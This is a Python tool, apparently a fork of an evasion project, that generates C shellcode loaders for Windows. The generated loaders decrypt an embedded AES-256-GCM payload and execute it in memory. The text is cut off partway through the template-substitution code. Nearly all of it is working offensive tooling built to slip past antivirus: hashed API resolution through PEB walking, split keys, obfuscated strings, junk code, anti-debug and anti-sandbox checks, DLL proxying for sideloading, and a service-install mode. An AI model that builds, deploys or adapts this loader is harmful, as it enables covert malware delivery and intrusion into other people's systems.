#!/usr/bin/env python3
"""
Blk Wraith - Hardened AES-256-GCM Encrypted Shellcode Loader
Inspired from Kairos Evader by Tyler Ramsbey
Hardened fork: authenticated AES-256-GCM, split runtime keys, PEB/hash-based
API resolution, optional anti-debug checks, safer memory handling, and
smaller/faster builds.

Usage:
    python3 blk-wraith.py --payload payload.bin --dll comctl32.dll
    python3 blk-wraith.py --payload payload.bin --dll comctl32.dll --proxy
    python3 blk-wraith.py --payload payload.bin --exe updater.exe
    python3 blk-wraith.py --payload payload.bin --exe updater.exe --delay 10
    python3 blk-wraith.py --payload Program.exe --exe updater.exe
    python3 blk-wraith.py --payload Program.exe --exe updater.exe --donut-args '-p "arg1 arg2"'
    python3 blk-wraith.py --payload Program.exe --exe Program.exe --service --service-name VulnSvc
"""
import argparse
import gzip
import json
import os
import random
import shlex
import shutil
import string
import struct
import subprocess
import sys
import tempfile
import urllib.request
from Crypto.Cipher import AES

try:
    import pefile
    HAS_PEFILE = True
except ImportError:
    HAS_PEFILE = False

VERSION = "1.0"
AUTHOR  = "inspired from Kairos Evader by Tyler Ramsbey"
TOOL    = "Blk Wraith"
DEFAULT_SERVICE_NAME = "WraithService"

WINBINDEX_API = "https://winbindex.m417z.com/data/by_filename_compressed/{}.json.gz"
MS_SYMBOL_URL = "https://msdl.microsoft.com/download/symbols/{}/{}/{}"


def fnv1a32(data: bytes) -> int:
    """32-bit FNV-1a used for compile-time API/module hashes."""
    h = 2166136261
    for byte in data:
        h ^= byte
        h = (h * 16777619) & 0xFFFFFFFF
    return h


def api_hash(name: str) -> int:
    """Hash a case-sensitive ASCII export name."""
    return fnv1a32(name.encode("ascii"))


def wide_hash_ci(name: str) -> int:
    """Hash a lowercase UTF-16LE module name, matching the C resolver."""
    return fnv1a32(name.lower().encode("utf-16-le"))


# \u2500\u2500\u2500 Winbindex DLL Download \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def fetch_winbindex_data(dll_name: str) -> dict:
    """Fetch DLL version data from Winbindex API."""
    url = WINBINDEX_API.format(dll_name)
    print(f"  [*] Fetching Winbindex data for {dll_name}...")
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "BlkWraith/1.0"})
        with urllib.request.urlopen(req, timeout=30) as resp:
            compressed = resp.read()
            decompressed = gzip.decompress(compressed)
            return json.loads(decompressed)
    except Exception as e:
        print(f"  [!] Failed to fetch Winbindex data: {e}")
        return None


def find_latest_x64(data: dict) -> dict:
    """Find the latest x64 version from Winbindex data."""
    candidates = []
    for file_hash, info in data.items():
        if not isinstance(info, dict):
            continue
        file_info = info.get("fileInfo", {})
        machine_type = file_info.get("machineType", 0)
        if machine_type == 0x8664 or machine_type == 34404:
            timestamp = file_info.get("timestamp", 0)
            virtual_size = file_info.get("virtualSize", 0)
            candidates.append({
                "hash": file_hash,
                "timestamp": timestamp,
                "virtual_size": virtual_size,
                "info": info
            })
    if not candidates:
        return None
    candidates.sort(key=lambda x: x["timestamp"], reverse=True)
    return candidates[0]


def build_download_url(dll_name: str, entry: dict) -> str:
    """Build the Microsoft symbol server download URL."""
    file_info = entry["info"].get("fileInfo", {})
    timestamp = file_info.get("timestamp", 0)
    virtual_size = file_info.get("virtualSize", 0)
    time_hex = format(timestamp, 'X')
    size_hex = format(virtual_size, 'x')
    folder = f"{time_hex}{size_hex}"
    return MS_SYMBOL_URL.format(dll_name, folder, dll_name)


def download_dll(dll_name: str, output_path: str) -> bool:
    """Download a DLL from Microsoft via Winbindex."""
    data = fetch_winbindex_data(dll_name)
    if not data:
        return False
    entry = find_latest_x64(data)
    if not entry:
        print(f"  [!] No x64 version found for {dll_name}")
        return False
    url = build_download_url(dll_name, entry)
    print(f"  [*] Downloading from Microsoft Symbol Server...")
    print(f"  [*] URL: {url}")
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "BlkWraith/1.0"})
        with urllib.request.urlopen(req, timeout=60) as resp:
            dll_data = resp.read()
        with open(output_path, "wb") as f:
            f.write(dll_data)
        file_size = os.path.getsize(output_path)
        print(f"  [+] Downloaded {dll_name} ({file_size:,} bytes)")
        return True
    except Exception as e:
        print(f"  [!] Download failed: {e}")
        return False


# \u2500\u2500\u2500 DLL Export Proxying \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def get_dll_exports(dll_path: str) -> list:
    """Extract named exports from a DLL using pefile."""
    if not HAS_PEFILE:
        print("  [!] pefile not installed. Install with: pip install pefile")
        sys.exit(1)
    pe = pefile.PE(dll_path)
    if not hasattr(pe, 'DIRECTORY_ENTRY_EXPORT'):
        print(f"  [!] No exports found in {dll_path}")
        return []
    exports = []
    for exp in pe.DIRECTORY_ENTRY_EXPORT.symbols:
        if exp.name:
            exports.append(exp.name.decode())
    return exports


def generate_proxy_c(exports: list, forward_name: str) -> str:
    """Generate C source for proxy \u2014 loads real DLL and resolves function pointers."""
    lines = []
    lines.append(f"__attribute__((used)) FARPROC fpTable[{len(exports)}] = {{0}};")
    lines.append(f"HMODULE hRealDll = NULL;")
    lines.append("")
    lines.append("void loadRealDll(void) {")
    lines.append(f"    if (hRealDll) return;")
    lines.append(f'    char p[MAX_PATH];')
    lines.append(f'    UINT n = GetSystemDirectoryA(p, MAX_PATH);')
    lines.append(f'    const char* tail = "\\\\{forward_name}.dll";')
    lines.append(f'    if (!n || n >= MAX_PATH) return;')
    lines.append(f'    int i = 0;')
    lines.append(f'    while (tail[i] && n + i + 1 < MAX_PATH) {{ p[n + i] = tail[i]; i++; }}')
    lines.append(f'    p[n + i] = 0;')
    lines.append(f'    hRealDll = LoadLibraryA(p);')
    lines.append(f'    if (!hRealDll) return;')
    for i, name in enumerate(exports):
        lines.append(f'    fpTable[{i}] = GetProcAddress(hRealDll, "{name}");')
    lines.append("}")
    return "\n".join(lines)


def generate_proxy_asm(exports: list) -> str:
    """Generate assembly trampolines that jump to real functions."""
    lines = []
    lines.append("    .text")
    lines.append("")
    lines.append("    .extern fpTable")
    lines.append("")
    for i, name in enumerate(exports):
        offset = i * 8
        lines.append(f"    .global {name}")
        lines.append(f"    .def {name}; .scl 2; .type 32; .endef")
        lines.append(f"{name}:")
        lines.append(f"    lea fpTable(%rip), %rax")
        lines.append(f"    mov {offset}(%rax), %rax")
        lines.append(f"    jmp *%rax")
        lines.append("")
    return "\n".join(lines)


# \u2500\u2500\u2500 Randomization Helpers \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def rand_name(length=None):
    """Generate a random C-safe identifier."""
    if length is None:
        length = random.randint(6, 14)
    first = random.choice(string.ascii_letters + "_")
    rest = ''.join(random.choices(string.ascii_letters + string.digits + "_", k=length - 1))
    return first + rest


def rand_int():
    """Generate a random integer for junk operations."""
    return random.randint(1, 50000)


def generate_junk_lines(count=None):
    """Generate random junk code lines that compile but do nothing meaningful."""
    if count is None:
        count = random.randint(2, 6)
    lines = []
    for _ in range(count):
        choice = random.randint(0, 7)
        v = rand_name(8)
        if choice == 0:
            lines.append(f"    int {v} = {rand_int()} + {rand_int()}; (void){v};")
        elif choice == 1:
            lines.append(f"    volatile int {v} = {rand_int()} ^ {rand_int()};")
        elif choice == 2:
            lines.append(f"    char {v}[] = \"{rand_name(random.randint(3, 8))}\"; (void){v};")
        elif choice == 3:
            lines.append(f"    if ({rand_int()} > {rand_int() + 50001}) {{ volatile int {v} = {rand_int()}; }}")
        elif choice == 4:
            lines.append(f"    volatile unsigned long {v} = {rand_int()} * {rand_int()};")
        elif choice == 5:
            lines.append(f"    for (int {v} = 0; {v} < {random.randint(1, 3)}; {v}++) {{ volatile int {rand_name(6)} = {rand_int()}; }}")
        elif choice == 6:
            lines.append(f"    volatile unsigned long {v} = (unsigned long)({rand_int()} * {random.randint(1, 100)});")
        elif choice == 7:
            lines.append(f"    DWORD {v} = 0; {v} += {rand_int()}; (void){v};")
    return "\n".join(lines)


def generate_junk_functions(count=None):
    """Generate complete junk functions that never get called meaningfully."""
    if count is None:
        count = random.randint(2, 5)
    functions = []
    for _ in range(count):
        fname = rand_name(10)
        ret_type = random.choice(["int", "DWORD", "void"])
        body = generate_junk_lines(random.randint(2, 5))
        if ret_type == "void":
            ret_stmt = ""
        elif ret_type == "int":
            ret_stmt = f"\n    return {rand_int()};"
        else:
            ret_stmt = f"\n    return (DWORD){rand_int()};"
        func = f"""
static {ret_type} {fname}() {{
{body}{ret_stmt}
}}
"""
        functions.append(func)
    return "\n".join(functions)


# \u2500\u2500\u2500 C Source Generation \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

# ── Blk Wraith hardened source generator ─────────────────────────────────────

def _unique_name(used: set, length: int = 12) -> str:
    while True:
        name = rand_name(length)
        if name not in used:
            used.add(name)
            return name


def _c_array(data: bytes) -> str:
    return ", ".join(f"0x{b:02x}" for b in data)


def generate_source(key: bytes, nonce: bytes, tag: bytes, fmt: str, delay: int,
                    proxy_c: str = "", service: bool = False,
                    service_name: str = DEFAULT_SERVICE_NAME,
                    console: bool = False, anti_debug: bool = False) -> str:
    """Generate a randomized C loader source with runtime API resolution.

    Hardening over the upstream generator:
      - AES-256-GCM payload decryption through dynamically resolved CNG APIs
      - key material stored as two XOR shares, reconstructed and wiped at runtime
      - PEB walk + FNV-1a export hashing for ntdll/kernel32 APIs (no static
        imports of the memory/thread APIs)
      - optional PEB/NtQueryInformationProcess anti-debug checks
    """
    used = set()
    n = {}
    for key_name in (
        "ci_w", "ci_a", "api_h", "get_peb", "find_mod", "find_exp",
        "resolve", "wipe", "chk_dbg", "run", "spawn_wait", "spawn_detach",
        "p_alloc", "p_prot", "p_free", "p_flush", "p_cthr", "p_wait",
        "p_close", "p_delay", "p_time", "p_query", "p_loadlib",
        "key_a", "key_b", "nonce", "tag", "bc_name",
    ):
        n[key_name] = _unique_name(used, 12)

    # Runtime key reconstruction: key = share_a ^ share_b
    mask = os.urandom(32)
    share_a = bytes(a ^ b for a, b in zip(key, mask))
    share_b = mask

    # Obfuscated "bcrypt.dll" string
    bc_xor = 0x5A
    bc_name = bytes(b ^ bc_xor for b in b"bcrypt.dll\x00")

    arrays = "\n".join([
        f"static unsigned char {n['key_a']}[32] = {{ {_c_array(share_a)} }};",
        f"static unsigned char {n['key_b']}[32] = {{ {_c_array(share_b)} }};",
        f"static unsigned char {n['nonce']}[12] = {{ {_c_array(nonce)} }};",
        f"static unsigned char {n['tag']}[16] = {{ {_c_array(tag)} }};",
        f"static unsigned char {n['bc_name']}[12] = {{ {_c_array(bc_name)} }};",
    ])

    if delay > 0:
        delay_code = f"""    {{
        ULONGLONG t0 = 0, t1 = 0;
        LARGE_INTEGER li;
        {n['p_time']}(&li);
        t0 = (ULONGLONG)li.QuadPart;
        li.QuadPart = -((LONGLONG){delay} * 10000000LL);
        {n['p_delay']}(FALSE, &li);
        {n['p_time']}(&li);
        t1 = (ULONGLONG)li.QuadPart;
        if (t1 - t0 + 5000000ULL < (ULONGLONG){delay} * 10000000ULL) return 0;
    }}"""
    else:
        delay_code = ""

    if anti_debug:
        dbg_code = f"    if ({n['chk_dbg']}()) return 0;"
        chk_func = f"""
static int {n['chk_dbg']}(void) {{
    BYTE* peb = (BYTE*){n['get_peb']}();
    if (!peb) return 0;
    if (peb[2]) return 1;
#ifdef _WIN64
    if (*(DWORD*)(peb + 0xBC) & 0x70) return 1;
#else
    if (*(DWORD*)(peb + 0x68) & 0x70) return 1;
#endif
    if ({n['p_query']}) {{
        HANDLE port = NULL;
        ULONG ret = 0;
        LONG st = {n['p_query']}((HANDLE)-1, 7, &port, sizeof(port), &ret);
        if (st >= 0 && port) return 1;
        ULONG flags = 1;
        st = {n['p_query']}((HANDLE)-1, 0x1F, &flags, sizeof(flags), &ret);
        if (st >= 0 && flags == 0) return 1;
    }}
    return 0;
}}
"""
    else:
        dbg_code = ""
        chk_func = ""

    if fmt == "dll":
        load_proxy = "        loadRealDll();" if proxy_c else ""
        entry_code = f"""BOOL WINAPI DllMain(HINSTANCE hDll, DWORD dwReason, LPVOID lpReserved) {{
    (void)hDll;
    (void)lpReserved;
    if (dwReason == DLL_PROCESS_ATTACH) {{
{load_proxy}
        if ({n['resolve']}()) {n['spawn_detach']}();
    }}
    return TRUE;
}}"""
    else:
        exe_entry = "void entry(void)"
        entry_junk = generate_junk_lines(random.randint(1, 2))
        if service:
            v_status_handle = _unique_name(used, 10)
            v_status        = _unique_name(used, 10)
            v_stop_event    = _unique_name(used, 10)
            v_handler       = _unique_name(used, 10)
            v_service_main  = _unique_name(used, 10)
            v_table         = _unique_name(used, 10)
            v_ready         = _unique_name(used, 10)
            svc_name = service_name.replace("\\", "\\\\").replace('"', '\\"')
            entry_code = f"""SERVICE_STATUS_HANDLE {v_status_handle} = NULL;
SERVICE_STATUS {v_status} = {{0}};
HANDLE {v_stop_event} = NULL;

void WINAPI {v_handler}(DWORD dwControl) {{
    if (dwControl == SERVICE_CONTROL_STOP || dwControl == SERVICE_CONTROL_SHUTDOWN) {{
        {v_status}.dwCurrentState = SERVICE_STOP_PENDING;
        SetServiceStatus({v_status_handle}, &{v_status});
        if ({v_stop_event}) SetEvent({v_stop_event});
    }}
}}

void WINAPI {v_service_main}(DWORD argc, LPSTR *argv) {{
    (void)argc;
    (void)argv;
    {v_status_handle} = RegisterServiceCtrlHandlerA("{svc_name}", {v_handler});
    if (!{v_status_handle}) return;
    {v_status}.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    {v_status}.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    {v_status}.dwCurrentState = SERVICE_RUNNING;
    SetServiceStatus({v_status_handle}, &{v_status});
    {v_stop_event} = CreateEventA(NULL, TRUE, FALSE, NULL);
    {n['spawn_wait']}();
    {v_status}.dwCurrentState = SERVICE_STOPPED;
    SetServiceStatus({v_status_handle}, &{v_status});
}}

{exe_entry} {{
    int {v_ready} = {n['resolve']}();
    SERVICE_TABLE_ENTRYA {v_table}[] = {{
        {{ (LPSTR)"{svc_name}", (LPSERVICE_MAIN_FUNCTIONA){v_service_main} }},
        {{ NULL, NULL }}
    }};
    if (!StartServiceCtrlDispatcherA({v_table})) {{
        // Not launched by the service control manager - run the payload directly
        if ({v_ready}) {n['spawn_wait']}();
    }}
    return;
}}"""
        else:
            entry_code = f"""{exe_entry} {{
{entry_junk}
    if ({n['resolve']}()) {n['spawn_wait']}();
    return;
}}"""

    template = r'''#include <windows.h>
@@SERVICE_INCLUDE@@
#include <bcrypt.h>

typedef struct _WB_LIST { struct _WB_LIST* Flink; struct _WB_LIST* Blink; } WB_LIST;
typedef struct _WB_US { USHORT Length; USHORT MaximumLength; WCHAR* Buffer; } WB_US;

typedef LONG (NTAPI *tAlloc)(HANDLE, PVOID*, ULONG_PTR, SIZE_T*, ULONG, ULONG);
typedef LONG (NTAPI *tProt)(HANDLE, PVOID*, SIZE_T*, ULONG, ULONG*);
typedef LONG (NTAPI *tFree)(HANDLE, PVOID*, SIZE_T*, ULONG);
typedef LONG (NTAPI *tFlush)(HANDLE, PVOID, SIZE_T);
typedef LONG (NTAPI *tCThr)(HANDLE*, DWORD, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef LONG (NTAPI *tWait)(HANDLE, BOOLEAN, LARGE_INTEGER*);
typedef LONG (NTAPI *tClose)(HANDLE);
typedef LONG (NTAPI *tDelay)(BOOLEAN, LARGE_INTEGER*);
typedef LONG (NTAPI *tTime)(LARGE_INTEGER*);
typedef LONG (NTAPI *tQuery)(HANDLE, ULONG, PVOID, ULONG, ULONG*);
typedef HMODULE (WINAPI *tLoadLib)(LPCSTR);
typedef LONG (NTAPI *tOpenAlg)(BCRYPT_ALG_HANDLE*, LPCWSTR, LPCWSTR, ULONG);
typedef LONG (NTAPI *tSetProp)(BCRYPT_HANDLE, LPCWSTR, PUCHAR, ULONG, ULONG);
typedef LONG (NTAPI *tGenKey)(BCRYPT_ALG_HANDLE, BCRYPT_KEY_HANDLE*, PUCHAR, ULONG, PUCHAR, ULONG, ULONG);
typedef LONG (NTAPI *tDecrypt)(BCRYPT_KEY_HANDLE, PUCHAR, ULONG, VOID*, PUCHAR, ULONG, PUCHAR, ULONG, ULONG*, ULONG);
typedef LONG (NTAPI *tDestroy)(BCRYPT_KEY_HANDLE);
typedef LONG (NTAPI *tCloseAlg)(BCRYPT_ALG_HANDLE, ULONG);

static tAlloc @@P_ALLOC@@;
static tProt @@P_PROT@@;
static tFree @@P_FREE@@;
static tFlush @@P_FLUSH@@;
static tCThr @@P_CTHR@@;
static tWait @@P_WAIT@@;
static tClose @@P_CLOSE@@;
static tDelay @@P_DELAY@@;
static tTime @@P_TIME@@;
static tQuery @@P_QUERY@@;
static tLoadLib @@P_LOADLIB@@;

@@ARRAYS@@

extern unsigned char _binary_payload_enc_start[];
extern unsigned char _binary_payload_enc_end[];

static ULONG @@CI_W@@(const WCHAR* s, ULONG n) {
    ULONG h = 2166136261u;
    ULONG i;
    for (i = 0; i < n; i++) {
        USHORT c = (USHORT)s[i];
        if (c >= 'A' && c <= 'Z') c += 32;
        h ^= (ULONG)(c & 0xFF);
        h *= 16777619u;
        h ^= (ULONG)((c >> 8) & 0xFF);
        h *= 16777619u;
    }
    return h;
}

static ULONG @@CI_A@@(const char* s) {
    ULONG h = 2166136261u;
    while (*s) {
        unsigned char c = (unsigned char)*s++;
        if (c >= 'A' && c <= 'Z') c += 32;
        h ^= c;
        h *= 16777619u;
    }
    return h;
}

static ULONG @@API_H@@(const char* s) {
    ULONG h = 2166136261u;
    while (*s) {
        h ^= (unsigned char)*s++;
        h *= 16777619u;
    }
    return h;
}

static PVOID @@GET_PEB@@(void) {
#ifdef _WIN64
    return (PVOID)__readgsqword(0x60);
#else
    return (PVOID)__readfsdword(0x30);
#endif
}

static PVOID @@FIND_MOD@@(ULONG name_hash) {
    BYTE* peb = (BYTE*)@@GET_PEB@@();
    BYTE* ldr;
    DWORD head_off, entry_off, base_off, name_off;
    WB_LIST* head;
    WB_LIST* cur;
    if (!peb) return NULL;
#ifdef _WIN64
    ldr = *(BYTE**)(peb + 0x18);
    head_off = 0x20; entry_off = 0x10; base_off = 0x30; name_off = 0x58;
#else
    ldr = *(BYTE**)(peb + 0x0C);
    head_off = 0x14; entry_off = 0x08; base_off = 0x18; name_off = 0x2C;
#endif
    if (!ldr) return NULL;
    head = (WB_LIST*)(ldr + head_off);
    cur = head->Flink;
    while (cur && cur != head) {
        BYTE* ent = (BYTE*)cur - entry_off;
        PVOID base = *(PVOID*)(ent + base_off);
        WB_US* us = (WB_US*)(ent + name_off);
        if (base && us->Buffer && us->Length >= 2 &&
            @@CI_W@@(us->Buffer, (ULONG)(us->Length / 2)) == name_hash)
            return base;
        cur = cur->Flink;
    }
    return NULL;
}

static PVOID @@FIND_EXP@@(PVOID base, ULONG hash, int depth) {
    BYTE* mod = (BYTE*)base;
    BYTE* nt;
    BYTE* opt;
    BYTE* exp;
    WORD magic;
    DWORD exp_rva, exp_size, num_names, addr_funcs, addr_names, addr_ords, i;
    if (!base || depth > 4) return NULL;
    if (*(WORD*)mod != 0x5A4D) return NULL;
    nt = mod + *(DWORD*)(mod + 0x3C);
    if (*(DWORD*)nt != 0x00004550) return NULL;
    opt = nt + 24;
    magic = *(WORD*)opt;
    if (magic == 0x20B) {
        exp_rva = *(DWORD*)(opt + 112);
        exp_size = *(DWORD*)(opt + 116);
    } else if (magic == 0x10B) {
        exp_rva = *(DWORD*)(opt + 96);
        exp_size = *(DWORD*)(opt + 100);
    } else {
        return NULL;
    }
    if (!exp_rva || exp_rva >= 0x10000000) return NULL;
    exp = mod + exp_rva;
    num_names = *(DWORD*)(exp + 24);
    addr_funcs = *(DWORD*)(exp + 28);
    addr_names = *(DWORD*)(exp + 32);
    addr_ords = *(DWORD*)(exp + 36);
    for (i = 0; i < num_names; i++) {
        DWORD nrva = *(DWORD*)(mod + addr_names + i * 4);
        const char* nm = (const char*)(mod + nrva);
        if (@@API_H@@(nm) == hash) {
            WORD ord = *(WORD*)(mod + addr_ords + i * 2);
            DWORD frva = *(DWORD*)(mod + addr_funcs + ord * 4);
            if (frva >= exp_rva && frva < exp_rva + exp_size) {
                const char* fwd = (const char*)(mod + frva);
                const char* dot = NULL;
                const char* p;
                char mname[64];
                char fname[128];
                int ml, k, fl;
                PVOID fbase;
                for (p = fwd; *p; p++) if (*p == '.') dot = p;
                if (!dot) return NULL;
                ml = (int)(dot - fwd);
                if (ml <= 0 || ml > 55) return NULL;
                for (k = 0; k < ml; k++) mname[k] = fwd[k];
                if (!(k >= 4 &&
                      (mname[k-4] == 'd' || mname[k-4] == 'D') &&
                      (mname[k-3] == 'l' || mname[k-3] == 'L') &&
                      (mname[k-2] == 'l' || mname[k-2] == 'L'))) {
                    mname[k++] = '.';
                    mname[k++] = 'd';
                    mname[k++] = 'l';
                    mname[k++] = 'l';
                }
                mname[k] = 0;
                if (dot[1] == '#') return NULL;
                fl = 0;
                while (dot[1 + fl] && fl < 127) {
                    fname[fl] = dot[1 + fl];
                    fl++;
                }
                fname[fl] = 0;
                fbase = @@FIND_MOD@@(@@CI_A@@(mname));
                if (!fbase) return NULL;
                return @@FIND_EXP@@(fbase, @@API_H@@(fname), depth + 1);
            }
            return (PVOID)(mod + frva);
        }
    }
    return NULL;
}

static int @@RESOLVE@@(void) {
    PVOID nt = @@FIND_MOD@@(@@H_NTDLL@@);
    PVOID k32 = @@FIND_MOD@@(@@H_KERNEL32@@);
    if (!nt || !k32) return 0;
    @@P_ALLOC@@ = (tAlloc)@@FIND_EXP@@(nt, @@H_NT_ALLOC@@, 0);
    @@P_PROT@@  = (tProt)@@FIND_EXP@@(nt, @@H_NT_PROT@@, 0);
    @@P_FREE@@  = (tFree)@@FIND_EXP@@(nt, @@H_NT_FREE@@, 0);
    @@P_FLUSH@@ = (tFlush)@@FIND_EXP@@(nt, @@H_NT_FLUSH@@, 0);
    @@P_CTHR@@  = (tCThr)@@FIND_EXP@@(nt, @@H_NT_CTHR@@, 0);
    @@P_WAIT@@  = (tWait)@@FIND_EXP@@(nt, @@H_NT_WAIT@@, 0);
    @@P_CLOSE@@ = (tClose)@@FIND_EXP@@(nt, @@H_NT_CLOSE@@, 0);
    @@P_DELAY@@ = (tDelay)@@FIND_EXP@@(nt, @@H_NT_DELAY@@, 0);
    @@P_TIME@@  = (tTime)@@FIND_EXP@@(nt, @@H_NT_TIME@@, 0);
    @@P_QUERY@@ = (tQuery)@@FIND_EXP@@(nt, @@H_NT_QUERY@@, 0);
    @@P_LOADLIB@@ = (tLoadLib)@@FIND_EXP@@(k32, @@H_LOADLIB@@, 0);
    if (!@@P_ALLOC@@ || !@@P_PROT@@ || !@@P_FREE@@ || !@@P_FLUSH@@ ||
        !@@P_CTHR@@ || !@@P_WAIT@@ || !@@P_CLOSE@@ || !@@P_DELAY@@ ||
        !@@P_TIME@@ || !@@P_LOADLIB@@)
        return 0;
    return 1;
}

static void @@WIPE@@(volatile unsigned char* p, SIZE_T n) {
    while (n--) *p++ = 0;
}

@@JUNK_FUNCS@@

@@CHECK_DBG_FUNC@@

static LONG NTAPI @@RUN@@(PVOID param);

static int @@SPAWN_WAIT@@(void) {
    HANDLE h = NULL;
    LONG st;
    if (!@@P_CTHR@@ || !@@P_WAIT@@ || !@@P_CLOSE@@) return 0;
    st = @@P_CTHR@@(&h, 0x1FFFFF, NULL, (HANDLE)-1, (PVOID)@@RUN@@, NULL,
                    0, 0, 0, 0, NULL);
    if (st < 0 || !h) return 0;
    @@P_WAIT@@(h, FALSE, NULL);
    @@P_CLOSE@@(h);
    return 1;
}

static int @@SPAWN_DETACH@@(void) {
    HANDLE h = NULL;
    LONG st;
    if (!@@P_CTHR@@ || !@@P_CLOSE@@) return 0;
    st = @@P_CTHR@@(&h, 0x1FFFFF, NULL, (HANDLE)-1, (PVOID)@@RUN@@, NULL,
                    0, 0, 0, 0, NULL);
    if (st < 0 || !h) return 0;
    @@P_CLOSE@@(h);
    return 1;
}

@@PROXY_C@@

static LONG NTAPI @@RUN@@(PVOID param) {
    unsigned char kbuf[32];
    char modname[12];
    HMODULE hbc = NULL;
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE keyh = NULL;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO auth;
    void* mem = NULL;
    SIZE_T ct_len = (SIZE_T)(_binary_payload_enc_end - _binary_payload_enc_start);
    SIZE_T alloc_len = ct_len;
    SIZE_T prot_len = ct_len;
    SIZE_T free_len = 0;
    ULONG prot_old = 0;
    ULONG cb_out = 0;
    int executed = 0;
    int i;
    tOpenAlg f_open = NULL;
    tSetProp f_set = NULL;
    tGenKey f_gen = NULL;
    tDecrypt f_dec = NULL;
    tDestroy f_dky = NULL;
    tCloseAlg f_cl = NULL;
    (void)param;
@@DELAY_CODE@@
@@DBG_CODE@@
@@JUNK1@@
    for (i = 0; i < 32; i++)
        kbuf[i] = (unsigned char)(@@KEY_A@@[i] ^ @@KEY_B@@[i]);
    for (i = 0; i < 12; i++)
        modname[i] = (char)(@@BC_NAME@@[i] ^ @@BC_XOR@@);

    if (!@@P_LOADLIB@@) goto cleanup;
    hbc = @@P_LOADLIB@@(modname);
    @@WIPE@@((volatile unsigned char*)modname, sizeof(modname));
    if (!hbc) goto cleanup;

    f_open = (tOpenAlg)@@FIND_EXP@@(hbc, @@H_BC_OPEN@@, 0);
    f_set  = (tSetProp)@@FIND_EXP@@(hbc, @@H_BC_SET@@, 0);
    f_gen  = (tGenKey)@@FIND_EXP@@(hbc, @@H_BC_GEN@@, 0);
    f_dec  = (tDecrypt)@@FIND_EXP@@(hbc, @@H_BC_DEC@@, 0);
    f_dky  = (tDestroy)@@FIND_EXP@@(hbc, @@H_BC_DKY@@, 0);
    f_cl   = (tCloseAlg)@@FIND_EXP@@(hbc, @@H_BC_CLOSE@@, 0);
    if (!f_open || !f_set || !f_gen || !f_dec || !f_dky || !f_cl)
        goto cleanup;

    if (f_open(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) goto cleanup;
    if (f_set(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
              sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) goto cleanup;
    if (f_gen(alg, &keyh, NULL, 0, kbuf, 32, 0) < 0) goto cleanup;

    @@WIPE@@((volatile unsigned char*)kbuf, sizeof(kbuf));
    @@WIPE@@((volatile unsigned char*)@@KEY_A@@, sizeof(@@KEY_A@@));
    @@WIPE@@((volatile unsigned char*)@@KEY_B@@, sizeof(@@KEY_B@@));
@@JUNK2@@

    if (@@P_ALLOC@@((HANDLE)-1, &mem, 0, &alloc_len,
                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) < 0 || !mem)
        goto cleanup;

    {
        volatile unsigned char* zp = (volatile unsigned char*)&auth;
        for (i = 0; i < (int)sizeof(auth); i++) zp[i] = 0;
    }
    auth.cbSize = (ULONG)sizeof(auth);
    auth.dwInfoVersion = 1;
    auth.pbNonce = (PUCHAR)@@NONCE@@;
    auth.cbNonce = 12;
    auth.pbTag = (PUCHAR)@@TAG@@;
    auth.cbTag = 16;

    if (f_dec(keyh, (PUCHAR)_binary_payload_enc_start, (ULONG)ct_len,
              &auth, NULL, 0, (PUCHAR)mem, (ULONG)ct_len, &cb_out, 0) < 0)
        goto cleanup;
    if (cb_out != (ULONG)ct_len) goto cleanup;

    if (@@P_PROT@@((HANDLE)-1, &mem, &prot_len, PAGE_EXECUTE_READ, &prot_old) < 0)
        goto cleanup;
    @@P_FLUSH@@((HANDLE)-1, mem, ct_len);
    ((void (*)(void))mem)();
    executed = 1;

cleanup:
    @@WIPE@@((volatile unsigned char*)kbuf, sizeof(kbuf));
    @@WIPE@@((volatile unsigned char*)@@KEY_A@@, sizeof(@@KEY_A@@));
    @@WIPE@@((volatile unsigned char*)@@KEY_B@@, sizeof(@@KEY_B@@));
    if (mem) {
        if (!executed) @@WIPE@@((volatile unsigned char*)mem, ct_len);
        @@P_FREE@@((HANDLE)-1, &mem, &free_len, MEM_RELEASE);
    }
    if (keyh && f_dky) f_dky(keyh);
    if (alg && f_cl) f_cl(alg, 0);
    return 0;
}

@@ENTRY_CODE@@
'''

    replacements = {
        "@@SERVICE_INCLUDE@@": "#include <winsvc.h>" if service else "",
